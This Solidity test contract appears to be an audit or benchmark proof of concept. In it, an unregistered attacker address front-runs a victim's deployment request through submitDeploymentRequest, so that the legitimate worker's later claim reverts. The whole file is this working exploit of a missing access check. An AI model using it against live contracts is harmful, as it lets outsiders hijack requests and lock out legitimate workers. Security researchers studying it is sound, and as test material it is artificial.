// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L10_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );
    }

    function _claimData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registers; attacker remains unregistered.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");
        assertEq(blueprint.getWorkerPublicKey(WORKER).length, 2);
        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0);

        // Baseline: a registered worker can claim a fresh Issued request.
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createRequest(pid1);
        vm.startPrank(WORKER);
        bool okBefore = _probe("legitWorkerClaim", address(blueprint), _claimData(pid1, req1));
        vm.stopPrank();
        assertTrue(okBefore, "baseline legitimate claim failed");

        // Victim creates a fresh deployment request.
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createRequest(pid2);

        // Unregistered attacker picks up the request first.
        vm.prank(ATTACKER);
        bool attacked = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(attacked, "attacker pickup failed");

        // Legitimate worker's fresh claim now reverts because the request is already Pickup.
        vm.startPrank(WORKER);
        bool okAfter = _probe("legitWorkerClaim", address(blueprint), _claimData(pid2, req2));
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker claim unexpectedly succeeded");
    }
}
